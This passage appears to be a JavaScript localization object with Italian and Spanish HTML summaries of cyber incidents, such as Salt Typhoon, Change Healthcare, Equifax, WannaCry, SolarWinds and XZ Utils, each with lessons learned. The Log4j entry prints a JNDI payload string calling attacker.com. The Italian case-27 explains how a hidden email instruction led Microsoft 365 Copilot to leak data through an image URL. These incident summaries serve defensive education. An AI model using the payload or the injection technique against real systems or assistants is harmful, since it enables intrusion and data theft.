            <strong>RISOLUZIONE:</strong> Nel gennaio 2024 un'operazione statunitense autorizzata da un tribunale ha smantellato la KV-botnet. Lezioni: aggiornare per primi i dispositivi perimetrali, adottare MFA resistente al phishing e centralizzare i log con baseline comportamentali per riconoscere l'abuso di strumenti legittimi.
        `,
        "case-22": `
            <strong>CONTESTO:</strong> Venuto alla luce nel 2024 dopo le violazioni dei principali operatori statunitensi, Salt Typhoon è un gruppo di spionaggio sostenuto dalla Cina. Un advisory congiunto di 13 paesi dell'agosto 2025 ne ha descritto l'attività, almeno dal 2021, in 80 paesi e contro oltre 200 aziende statunitensi.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Vulnerabilità note e non corrette nei dispositivi perimetrali, non zero-day: Cisco IOS XE (CVE-2023-20198, CVE-2023-20273), Cisco Smart Install (CVE-2018-0171), Ivanti (CVE-2024-21887) e Palo Alto Networks (CVE-2024-3400).</li>
                <li><strong>Persistenza:</strong> Accesso di lunga durata ai router di backbone, provider-edge e customer-edge, con modifiche di configurazione che sopravvivono alle normali operazioni.</li>
                <li><strong>Obiettivo:</strong> Raccolta di tabulati e comunicazioni, compreso l'accesso ai sistemi di intercettazione legale (CALEA) usati per la sorveglianza autorizzata dai tribunali.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Una delle più grandi campagne di spionaggio nelle telecomunicazioni mai rese pubbliche, estesa a reti governative, di trasporto, alberghiere e militari.<br><br>
            <strong>RISOLUZIONE:</strong> L'advisory internazionale ha indicato tre aziende cinesi collegate alle operazioni. Lezioni: controlli di integrità delle configurazioni dei router, patch rapide dei dispositivi perimetrali e cifratura end-to-end per le comunicazioni sensibili.
        `,
        "case-23": `
            <strong>CONTESTO:</strong> Nel febbraio 2024 gli affiliati di ALPHV/BlackCat hanno colpito Change Healthcare (UnitedHealth Group), che elabora gran parte delle pratiche assicurative sanitarie statunitensi.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Accesso Iniziale:</strong> Il 12 febbraio sono state usate credenziali compromesse su un portale di accesso remoto Citrix privo di autenticazione a più fattori.</li>
                <li><strong>Tempo di Permanenza:</strong> Nove giorni di movimento laterale ed esfiltrazione di dati prima del rilascio del ransomware, il 21 febbraio.</li>
                <li><strong>Estorsione:</strong> UnitedHealth ha pagato un riscatto di 22 milioni di dollari in Bitcoin; secondo il suo CEO, l'azienda non ha riavuto i dati.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Settimane di disservizi per farmacie, ospedali e gestione dei rimborsi. 192,7 milioni di persone coinvolte: la più grande violazione sanitaria mai registrata negli USA.<br><br>
            <strong>RISOLUZIONE:</strong> Sono seguite audizioni al Congresso e UnitedHealth ha attivato l'MFA su tutti i sistemi esterni. Lezioni: MFA su ogni superficie di accesso remoto e gestione del rischio dei fornitori critici.
        `,
        "case-24": `
            <strong>CONTESTO:</strong> Vulnerabilità critica (CVSS 9.4) in Citrix NetScaler ADC e NetScaler Gateway, corretta il 10 ottobre 2023 ma sfruttata come zero-day da fine agosto 2023.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vulnerabilità:</strong> Lettura oltre i limiti del buffer, senza autenticazione, che espone memoria dell'appliance contenente token di sessione validi.</li>
                <li><strong>Sfruttamento:</strong> L'attaccante riusa il token rubato per impossessarsi di una sessione già autenticata: nessuna password e nessuna richiesta MFA.</li>
                <li><strong>Post-Sfruttamento:</strong> Gli affiliati di LockBit 3.0 hanno usato l'accesso per eseguire script, muoversi lateralmente e rilasciare ransomware.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Tra le vittime Boeing Distribution e la filiale statunitense di ICBC, la banca più grande del mondo. Migliaia di appliance erano ancora senza patch settimane dopo la correzione.<br><br>
            <strong>RISOLUZIONE:</strong> Applicare la patch e poi chiudere tutte le sessioni attive e persistenti: l'aggiornamento da solo non invalida i token già rubati. Un advisory congiunto CISA/FBI #StopRansomware ha condiviso gli IOC forniti da Boeing.
        `,
        "case-25": `
            <strong>CONTESTO:</strong> Nel gennaio 2024 Volexity ha segnalato un attore legato alla Cina che concatenava due zero-day nei gateway VPN Ivanti Connect Secure e Policy Secure. In pochi giorni è seguito lo sfruttamento di massa da parte di più attori.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vulnerabilità:</strong> CVE-2023-46805 (bypass dell'autenticazione, CVSS 8.2) e CVE-2024-21887 (command injection, CVSS 9.1), a cui si è aggiunta poi CVE-2024-21893 (SSRF).</li>
                <li><strong>Sfruttamento:</strong> Concatenate, permettono l'esecuzione di comandi sull'appliance senza autenticazione, usata per installare webshell e rubare credenziali.</li>
                <li><strong>Portata:</strong> Il 22 gennaio 2024 Censys contava oltre 26.000 gateway esposti, 412 dei quali già con una backdoor.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Compromissione proprio del dispositivo che dovrebbe proteggere l'accesso remoto. CISA ha avvertito che gli attaccanti potevano mantenere la persistenza a livello root anche dopo un ripristino di fabbrica.<br><br>
            <strong>RISOLUZIONE:</strong> La direttiva d'emergenza CISA 24-01 ha imposto alle agenzie federali di mitigare, poi disconnettere e ricostruire le appliance coinvolte. Lezioni: trattare le appliance perimetrali come bersagli di alto valore, con controlli di integrità esterni e patch rapide.
        `,
        "case-26": `
            <strong>CONTESTO:</strong> Nel 2017 gli attaccanti hanno violato Equifax, una delle tre agenzie di credito statunitensi, attraverso un portale pubblico per i reclami basato su Apache Struts.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Vulnerabilità:</strong> CVE-2017-5638, una OGNL injection in Apache Struts resa pubblica e corretta il 7 marzo 2017; il DHS ha avvisato Equifax il giorno dopo.</li>
                <li><strong>Errore:</strong> La patch non è mai stata applicata al portale reclami ACIS, che gli attaccanti hanno iniziato a sfruttare a metà maggio 2017.</li>
                <li><strong>Punto Cieco nel Rilevamento:</strong> Un certificato scaduto su un dispositivo di ispezione del traffico ha nascosto l'esfiltrazione cifrata per 76 giorni, fino al suo rinnovo a fine luglio.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Esposti i dati personali di circa 148 milioni di americani, oltre a residenti nel Regno Unito e in Canada.<br><br>
            <strong>RISOLUZIONE:</strong> Un accordo con FTC, CFPB e stati USA fino a 700 milioni di dollari; nel 2020 gli USA hanno incriminato quattro membri dell'esercito cinese. Lezioni: SLA di patch fatti rispettare, inventario completo degli asset e un monitoraggio che non possa guastarsi in silenzio.
        `,
        "case-27": `
            <strong>CONTESTO:</strong> Scoperta da Aim Labs nel gennaio 2025 e resa pubblica nel giugno 2025: una vulnerabilità critica (CVSS 9.3) in Microsoft 365 Copilot che permetteva a un attaccante esterno di esfiltrare dati con una sola email, senza alcun clic della vittima.<br><br>
            <strong>ANALISI TECNICA:</strong>
            <ul>
                <li><strong>Iniezione:</strong> Istruzioni nascoste in un'email dall'aspetto normale, scritte come se fossero rivolte al lettore umano per eludere i classificatori anti prompt injection (XPIA) di Microsoft.</li>
                <li><strong>Innesco:</strong> Quando l'utente chiede in seguito a Copilot qualcosa di collegato, il recupero porta l'email nel contesto accanto a dati interni privilegiati: una 'LLM scope violation'.</li>
                <li><strong>Esfiltrazione:</strong> Il modello viene indotto a inserire dati sensibili in un link o nell'URL di un'immagine che il client carica in automatico, consegnandoli all'attaccante.</li>
            </ul><br>
            <strong>EFFETTI E IMPATTO:</strong> Non è stato segnalato alcuno sfruttamento reale, ma ha dimostrato che qualsiasi agente che legge contenuti non fidati (email, pagine web, documenti) può essere rivolto contro il proprio utente.<br><br>
            <strong>RISOLUZIONE:</strong> Microsoft ha corretto la falla lato server nel maggio 2025, senza azioni richieste ai clienti. Lezioni dalla OWASP Top 10 per le applicazioni LLM: trattare come non fidati i contenuti recuperati, separare i livelli di fiducia e filtrare l'output del modello prima di mostrarlo.
        `
    },
    es: {
        "case-1": `
            <strong>CONTEXTO:</strong> Actor patrocinado por el estado (Corea del Norte) enfocado en financiar al régimen eludiendo sanciones internacionales mediante robos cibernéticos masivos y sustracción de criptomonedas.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Payload:</strong> Backdoor personalizada 'Manuscrypt'.</li>
                <li><strong>Ejecución:</strong> DLL Side-loading a través de binarios legítimos firmados para eludir sistemas EDR.</li>
                <li><strong>Infraestructura C2:</strong> Red proxy multinivel para enmascarar el tráfico de exfiltración.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Cientos de millones de dólares robados a nivel mundial (ej. robo al Banco de Bangladesh, Ronin Network). Compromiso severo de plataformas DeFi.<br><br>
            <strong>RESOLUCIÓN:</strong> Mejora de los protocolos de seguridad de la red SWIFT, sanciones internacionales y congelación de criptoactivos lavados por parte de fuerzas de trabajo globales.
        `,
        "case-2": `
            <strong>CONTEXTO:</strong> Epidemia global de ransomware en mayo de 2017. Los atacantes utilizaron 'EternalBlue', un exploit supuestamente desarrollado por la NSA y filtrado por los Shadow Brokers.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Explotación:</strong> Desbordamiento de búfer en el protocolo SMBv1 mediante paquetes manipulados.</li>
                <li><strong>Propagación:</strong> La puerta trasera DoublePulsar instaló el payload propagándolo automáticamente por redes LAN y WAN.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Más de 200.000 ordenadores infectados en 150 países. Interrupción crítica del NHS del Reino Unido, FedEx y logística global, causando miles de millones en daños.<br><br>
            <strong>RESOLUCIÓN:</strong> Un investigador (Marcus Hutchins) registró un dominio "kill-switch" incrustado en el código, deteniendo la propagación. Microsoft emitió parches de emergencia (KB4012598).
        `,
        "case-3": `
            <strong>CONTEXTO:</strong> Mayo de 2023, explotación zero-day por parte de la banda de ransomware Cl0p contra MOVEit Transfer de Progress Software, una solución de transferencia de archivos (MFT).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Inyección:</strong> Inyección SQL no autenticada (CVE-2023-34362) en el endpoint 'moveitisapi.dll'.</li>
                <li><strong>Web Shell:</strong> Despliegue de 'human2.aspx' para manipular Azure Blob Storage.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Exfiltración de datos altamente confidenciales que afectó a más de 60 millones de personas y miles de entidades gubernamentales y corporativas en todo el mundo.<br><br>
            <strong>RESOLUCIÓN:</strong> El proveedor lanzó parches de emergencia. Las organizaciones se vieron obligadas a rotar las credenciales de cuentas de servicio, tokens SAS de Azure y auditar los registros IIS.
        `,
        "case-4": `
            <strong>CONTEXTO:</strong> Descubierto en 2010, se cree que es un arma cibernética conjunta de EE. UU. e Israel destinada a sabotear el programa de enriquecimiento nuclear de Irán.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Zero-Days:</strong> Utilizó cuatro exploits 0-day, incluida la vulnerabilidad LNK (CVE-2010-2568).</li>
                <li><strong>Payload:</strong> Código inyectado en PLCs Siemens Simatic S7-300, alterando la velocidad de las centrífugas mientras falsificaba la telemetría normal mostrada a los operadores.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Destruyó físicamente unas 1.000 centrífugas nucleares en la instalación de Natanz, retrasando significativamente el programa nuclear. Cambió para siempre el panorama de la seguridad ICS/OT.<br><br>
            <strong>RESOLUCIÓN:</strong> El código finalmente escapó a internet. Siemens actualizó el firmware de los PLC y las industrias adoptaron estrictas arquitecturas de "air-gap" y zero-trust.
        `,
        "case-5": `
            <strong>CONTEXTO:</strong> Ataque a la cadena de suministro en julio de 2021. La banda REvil comprometió Kaseya VSA, una herramienta de monitorización remota utilizada por Proveedores de Servicios Gestionados (MSP).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vector:</strong> Omisión de autenticación y ejecución de comandos arbitrarios en servidores VSA.</li>
                <li><strong>Despliegue:</strong> Envió payloads maliciosos camuflados como "actualizaciones de software" legítimas, desactivando Windows Defender mediante PowerShell.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Hasta 1.500 empresas cliente cifradas a nivel mundial. Inactividad operativa masiva con una demanda de rescate inicial de 70 millones de dólares.<br><br>
            <strong>RESOLUCIÓN:</strong> Kaseya apagó los servidores SaaS inmediatamente y desplegó parches. Posteriormente, se obtuvo una clave de descifrado universal mediante operaciones policiales globales.
        `,
        "case-6": `
            <strong>CONTEXTO:</strong> Caída informática global en julio de 2024. No fue un ciberataque, sino un fallo catastrófico de control de calidad (QA) del proveedor CrowdStrike durante una actualización de su sensor.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Error Lógico:</strong> La actualización del Channel File 291 contenía una lectura de memoria fuera de los límites (referencia a un puntero nulo).</li>
                <li><strong>Kernel Panic:</strong> Como el sensor Falcon opera en el Ring 0 (Kernel), la lectura inválida provocó un BugCheck inmediato.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> 8,5 millones de dispositivos Windows entraron en un bucle de pantalla azul de la muerte (BSOD). Vuelos cancelados a nivel mundial, operaciones bancarias detenidas y hospitales interrumpidos.<br><br>
            <strong>RESOLUCIÓN:</strong> Requirió intervención manual (arrancar en Modo Seguro para eliminar el archivo .sys dañado). Posteriormente, CrowdStrike revisó por completo sus procedimientos de pruebas y despliegue escalonado.
        `,
        "case-7": `
            <strong>CONTEXTO:</strong> Ataque a la cadena de suministro en 2020 (atribuido al SVR ruso). Se infiltró en el proceso de compilación de la plataforma SolarWinds Orion.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Backdoor:</strong> Código malicioso 'SUNBURST' inyectado en la DLL legítima 'SolarWinds.Orion.Core.BusinessLayer.dll'.</li>
                <li><strong>Técnica:</strong> Ataques 'Golden SAML' para falsificar tokens de autenticación y evadir MFA, moviéndose lateralmente a entornos en la nube.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Compromiso de docenas de agencias gubernamentales de EE. UU. y empresas de Fortune 500. Exfiltración no detectada durante más de 9 meses.<br><br>
            <strong>RESOLUCIÓN:</strong> Reconstrucción total de las redes para las entidades afectadas. Directivas de emergencia de CISA que obligan a desconectar las instancias de Orion.
        `,
        "case-8": `
            <strong>CONTEXTO:</strong> Descubrimiento a finales de 2021 de una RCE crítica en la omnipresente biblioteca de registro de Java Apache Log4j (CVE-2021-44228).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Mecanismo:</strong> Inyección JNDI a través de búsquedas LDAP/RMI en cadenas de registro.</li>
                <li><strong>Exploit:</strong> El atacante envía un payload como <code>\${jndi:ldap://attacker.com/a}</code> para desencadenar la ejecución remota de código sin autenticación.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Afectó a miles de millones de dispositivos empresariales y servicios en la nube (AWS, iCloud, Steam). Escaneo masivo y explotación inmediata por parte de actores de amenazas.<br><br>
            <strong>RESOLUCIÓN:</strong> Parches de emergencia a nivel mundial a Log4j 2.17.1+. Implementación generalizada de reglas WAF para bloquear patrones de búsqueda JNDI.
        `,
        "case-9": `
            <strong>CONTEXTO:</strong> Software espía avanzado zero-click desarrollado por NSO Group, utilizado ampliamente para la vigilancia de periodistas, activistas y líderes mundiales.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vector:</strong> Exploits zero-click dirigidos a iMessage (FORCEDENTRY - CVE-2021-30860) y WhatsApp.</li>
                <li><strong>Exploit:</strong> PDF malformado que utiliza compresión JBIG2 para desencadenar un desbordamiento de enteros en CoreGraphics.</li>
                <li><strong>Capacidad:</strong> Acceso completo al micrófono, la cámara, el GPS y los mensajes cifrados (eludiendo el cifrado de extremo a extremo).</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Violaciones globales de los derechos humanos. Importantes repercusiones diplomáticas y exposición de extensos programas de vigilancia estatal.<br><br>
            <strong>RESOLUCIÓN:</strong> Apple y Google implementaron defensas avanzadas a nivel de hardware (por ejemplo, el Modo de aislamiento). NSO Group fue incluida en la Lista de entidades de EE. UU.
        `,
        "case-10": `
            <strong>CONTEXTO:</strong> Ataque de ransomware en mayo de 2021 por parte del grupo DarkSide dirigido al mayor oleoducto de combustible de los Estados Unidos.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Entrada:</strong> Credenciales de cuenta VPN heredadas comprometidas (descubiertas en filtraciones de datos anteriores) que carecían de MFA.</li>
                <li><strong>Cifrado:</strong> Sistemas de TI y facturación afectados, lo que obligó a un cierre operativo proactivo de la red OT para evitar la propagación.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Compras de pánico y escasez de combustible en toda la costa este de EE. UU. La empresa pagó un rescate de 4,4 millones de dólares en Bitcoin.<br><br>
            <strong>RESOLUCIÓN:</strong> El FBI recuperó con éxito una parte importante del rescate. Emisión de órdenes ejecutivas de EE. UU. que exigen normas de seguridad de oleoductos más estrictas.
        `,
        "case-11": `
            <strong>CONTEXTO:</strong> Grupo de actores de amenazas adolescentes altamente capacitados que vulneraron con éxito a importantes corporaciones tecnológicas utilizando ingeniería social agresiva.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vector:</strong> Intercambio de SIM (SIM swapping), compra de tokens de sesión y soborno de empleados.</li>
                <li><strong>Ejecución:</strong> Ataques de fatiga de MFA (envío masivo de solicitudes de 2FA hasta que el usuario aprueba) e ingeniería social a la mesa de ayuda para obtener acceso inicial.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Exfiltración de código fuente patentado de NVIDIA, Microsoft (Bing/Cortana), Samsung y Okta.<br><br>
            <strong>RESOLUCIÓN:</strong> Operación policial internacional que condujo al arresto de miembros clave en el Reino Unido y Brasil. Mayor enfoque de la industria en la MFA resistente al phishing (FIDO2).
        `,
        "case-12": `
            <strong>CONTEXTO:</strong> Tendencia creciente de robos financieros masivos dirigidos a vulnerabilidades en protocolos Web3 y puentes entre cadenas (cross-chain bridges).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Vulnerabilidades:</strong> Errores lógicos en contratos inteligentes, claves privadas de validadores de puentes comprometidas y ataques de préstamos rápidos (flash loans) que manipulan oráculos de precios.</li>
                <li><strong>Ejecución:</strong> Los atacantes explotan errores de contratos inteligentes para vaciar fondos de liquidez o acuñar tokens no autorizados.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Miles de millones de dólares perdidos anualmente (ej. Ronin Network $625M, Poly Network $610M). Grave desestabilización de los ecosistemas DeFi.<br><br>
            <strong>RESOLUCIÓN:</strong> Mayor dependencia de auditorías rigurosas de contratos inteligentes, programas de recompensas por errores (bug bounties) e implementación de redes de validadores descentralizadas.
        `,
        "case-13": `
            <strong>CONTEXTO:</strong> Operación Cronos (2024), un grupo de trabajo multinacional encargado de hacer cumplir la ley que desmanteló la infraestructura de LockBit, el RaaS más prolífico del mundo.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Payload:</strong> LockBit Black (v3.0) que utiliza un cifrado rápido de subprocesos múltiples y técnicas de "living-off-the-land" (LotL).</li>
                <li><strong>Desmantelamiento:</strong> La NCA y el FBI comprometieron el entorno de administración principal de LockBit, incautando el código fuente, las claves de descifrado y los datos de los afiliados.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Interrupción de miles de ataques potenciales. Golpe masivo al ecosistema RaaS y a la confianza de los afiliados.<br><br>
            <strong>RESOLUCIÓN:</strong> Lanzamiento de una herramienta de descifrado gratuita para las víctimas. Acusaciones y sanciones contra los principales operadores de LockBit a nivel mundial.
        `,
        "case-14": `
            <strong>CONTEXTO:</strong> Descubrimiento en 2024 de un ataque de cadena de suministro de varios años altamente sofisticado dirigido a la biblioteca de compresión de datos XZ Utils (CVE-2024-3094).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Ingeniería Social:</strong> El actor de amenazas 'Jia Tan' obtuvo el estado de mantenedor durante varios años a través de contribuciones persistentes.</li>
                <li><strong>Payload:</strong> Puerta trasera ofuscada inyectada en el proceso de compilación, modificando <code>liblzma</code> para interceptar conexiones SSH.</li>
                <li><strong>Ejecución:</strong> Permitía a los atacantes ejecutar código arbitrario a través de SSH utilizando una clave privada específica antes de la autenticación.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Evitó una puerta trasera global catastrófica en las principales distribuciones de Linux (Debian, Ubuntu, Fedora).<br><br>
            <strong>RESOLUCIÓN:</strong> Descubierto accidentalmente por un ingeniero de Microsoft que analizaba la latencia de SSH. Reversión inmediata de las versiones de XZ Utils en todas las distribuciones de Linux.
        `,
        "case-15": `
            <strong>CONTEXTO:</strong> La inminente crisis criptográfica ('Q-Day') en la que las computadoras cuánticas criptográficamente relevantes (CRQC) romperán la criptografía de clave pública actual.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Amenaza:</strong> El algoritmo de Shor que se ejecuta en un CRQC puede factorizar grandes números enteros y resolver el logaritmo discreto, haciendo que RSA, ECC y Diffie-Hellman queden obsoletos.</li>
                <li><strong>Estrategia:</strong> Los estados-nación están empleando tácticas 'Harvest Now, Decrypt Later' (HNDL), almacenando tráfico cifrado para su futura descifrado.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Compromiso total de comunicaciones seguras, firmas digitales y datos cifrados históricos.<br><br>
            <strong>RESOLUCIÓN:</strong> Estandarización del NIST de algoritmos de criptografía poscuántica (PQC) (ej. Kyber, Dilithium). Impulso global para la agilidad criptográfica en los sistemas empresariales.
        `,
        "case-16": `
            <strong>CONTEXTO:</strong> El 23 de diciembre de 2015, intrusiones en tres distribuidoras regionales ucranianas (oblenergos) dejaron sin electricidad a unos 225.000 clientes durante entre una y seis horas. La operación se atribuye a Sandworm (GRU ruso).<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> Correos de spear-phishing con documentos de Office con macros que instalaban BlackEnergy3, meses antes del ataque.</li>
                <li><strong>Ejecución:</strong> Las credenciales VPN robadas dieron acceso a la red SCADA; los atacantes usaron las propias HMI de los operadores para abrir los interruptores en remoto.</li>
                <li><strong>Bloqueo de la Recuperación:</strong> Un firmware malicioso inutilizó los convertidores serie-Ethernet de las subestaciones, KillDisk borró las estaciones de trabajo y los centros de llamadas sufrieron una denegación de servicio telefónica.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Hasta seis horas de apagón en pleno invierno. Las compañías tuvieron que pasar a operación manual, enviando equipos a las subestaciones.<br><br>
            <strong>RESOLUCIÓN:</strong> Investigación conjunta estadounidense (ICS-CERT, NERC E-ISAC, SANS). Lecciones: MFA en el acceso remoto, segmentación IT/OT y simulacros de operación manual dentro de la respuesta a incidentes.
        `,
        "case-17": `
            <strong>CONTEXTO:</strong> El 17 de diciembre de 2016 una subestación de transmisión cerca de Kiev quedó sin tensión, cortando durante cerca de una hora alrededor de una quinta parte del consumo eléctrico de la capital. El malware fue analizado por ESET (Industroyer) y Dragos (CrashOverride) y se atribuye a Sandworm.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Payloads:</strong> Cuatro módulos de protocolo (IEC 60870-5-101, IEC 60870-5-104, IEC 61850, OPC DA) envían comandos legítimos a seccionadores e interruptores: sin necesidad de exploits.</li>
                <li><strong>Automatización:</strong> Un lanzador ejecuta el ataque en una fecha y hora prefijadas; después un módulo wiper borra archivos para frenar la recuperación.</li>
                <li><strong>Sabotaje de Protecciones:</strong> Una herramienta DoS explota CVE-2015-5374 para dejar sin respuesta los relés de protección Siemens SIPROTEC.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Un corte breve, pero la prueba de que los ataques a la red eléctrica pueden automatizarse y reutilizarse contra cualquier operador que use estos protocolos estándar.<br><br>
            <strong>RESOLUCIÓN:</strong> Los operadores restablecieron el servicio pasando a control manual. Un sucesor, Industroyer2, fue detectado y detenido en Ucrania en abril de 2022. Lecciones: vigilar el tráfico de protocolos OT en busca de comandos anómalos y mantener actualizado el firmware de los relés.
        `,
        "case-18": `
            <strong>CONTEXTO:</strong> En 2017 los atacantes llegaron al Safety Instrumented System (SIS) Triconex de Schneider Electric de una planta petroquímica en Arabia Saudí. Errores en su código provocaron la parada de seguridad de la planta en junio y de nuevo en agosto de 2017, delatando la intrusión.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso:</strong> Phishing para el acceso inicial y después movimiento lateral de IT a OT; los actores permanecieron dentro casi un año antes de llegar a la estación de ingeniería del SIS.</li>
                <li><strong>Payload:</strong> Un framework disfrazado de herramienta legítima de Triconex cargó una puerta trasera en memoria en el firmware de los controladores de seguridad.</li>
                <li><strong>Debilidad Explotada:</strong> El selector de llave físico de los controladores se había dejado en modo PROGRAM, lo que permitía modificar en remoto la lógica de seguridad.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Dos paradas no planificadas. El verdadero peligro: un SIS desactivado junto con un ataque al proceso podría haber causado explosiones o fugas tóxicas.<br><br>
            <strong>RESOLUCIÓN:</strong> EE. UU. atribuyó las herramientas al instituto de investigación ruso TsNIIKhM y lo sancionó en 2020. Lecciones: mantener los controladores SIS en modo RUN, aislar las redes de seguridad y vigilar las estaciones de ingeniería.
        `,
        "case-19": `
            <strong>CONTEXTO:</strong> El 27 de junio de 2017 una actualización comprometida de M.E.Doc, software ucraniano de contabilidad fiscal, liberó NotPetya. Desde Ucrania se propagó a multinacionales de todo el mundo. EE. UU. y Reino Unido lo atribuyeron a la inteligencia militar rusa (GRU) en 2018.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> Compromiso de la cadena de suministro del mecanismo de actualización de M.E.Doc.</li>
                <li><strong>Propagación:</strong> Exploits SMB EternalBlue y EternalRomance, más credenciales robadas reutilizadas mediante PsExec y WMI: incluso los equipos totalmente parcheados quedaban infectados.</li>
                <li><strong>Payload:</strong> Cifra la tabla de archivos del disco y muestra una nota de rescate, pero no había recuperación posible: en la práctica, un wiper.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Más de 10.000 millones de dólares en daños estimados (Maersk, Merck, FedEx/TNT, Mondelez, Saint-Gobain). Solo Merck declaró pérdidas de unos 870 millones de dólares.<br><br>
            <strong>RESOLUCIÓN:</strong> En 2020 EE. UU. acusó a seis oficiales de la Unidad 74455 del GRU (Sandworm). Lecciones: tratar las actualizaciones de software como riesgo de cadena de suministro, segmentar las redes planas y mantener copias de seguridad offline.
        `,
        "case-20": `
            <strong>CONTEXTO:</strong> El 24 de febrero de 2022, día de la invasión rusa de Ucrania, decenas de miles de módems satelitales KA-SAT de toda Europa quedaron fuera de línea. La UE atribuyó el ataque a Rusia en mayo de 2022.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> Un appliance VPN mal configurado dio a los atacantes acceso al segmento de gestión de confianza de la red KA-SAT.</li>
                <li><strong>Ejecución:</strong> Comandos de gestión legítimos, enviados en masa a los módems, desplegaron AcidRain (un wiper MIPS identificado por SentinelOne) que sobrescribió su memoria flash.</li>
                <li><strong>Daños Colaterales:</strong> Unas 5.800 turbinas eólicas Enercon en Europa central, alrededor de 11 GW de potencia, perdieron la monitorización y el control remoto.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> Los módems tuvieron que sustituirse físicamente. Las turbinas siguieron produciendo en modo automático, pero muchos parques eólicos no tenían un canal de comunicación de respaldo.<br><br>
            <strong>RESOLUCIÓN:</strong> Enercon restableció la mayoría de las turbinas en pocas semanas con nuevos módems satelitales y enlaces LTE. Lecciones: una única dependencia de comunicaciones es un punto único de fallo, y los appliances perimetrales son objetivos prioritarios.
        `,
        "case-21": `
            <strong>CONTEXTO:</strong> En febrero de 2024 CISA, NSA y FBI (aviso AA24-038A) evaluaron con alta confianza que el grupo Volt Typhoon, patrocinado por el estado chino, se estaba posicionando en las redes IT de infraestructuras críticas de EE. UU. (comunicaciones, energía, transporte, agua) para poder lanzar ataques disruptivos en una crisis. Algunos accesos se remontaban al menos cinco años atrás.<br><br>
            <strong>ANÁLISIS TÉCNICO:</strong>
            <ul>
                <li><strong>Acceso Inicial:</strong> Vulnerabilidades conocidas o de día cero en appliances de red expuestos a internet.</li>
                <li><strong>Sigilo:</strong> Living off the land: herramientas nativas como wmic, netsh y ntdsutil en lugar de malware, con la base de datos de Active Directory (NTDS.dit) extraída mediante Volume Shadow Copies para comprometer todo el dominio.</li>
                <li><strong>Infraestructura:</strong> Tráfico enrutado a través de la KV-botnet, formada por routers SOHO al final de su vida útil que ya no recibían parches de seguridad.</li>
            </ul><br>
            <strong>IMPACTO Y EFECTOS:</strong> No se observaron acciones destructivas, pero sí un acceso persistente y difícil de detectar, orientado al movimiento lateral hacia los sistemas OT.<br><br>
            <strong>RESOLUCIÓN:</strong> En enero de 2024 una operación estadounidense autorizada judicialmente desmanteló la KV-botnet. Lecciones: parchear primero los dispositivos perimetrales, desplegar MFA resistente al phishing y centralizar los registros con líneas base de comportamiento para detectar el abuso de herramientas legítimas.
        `,
        "case-22": `
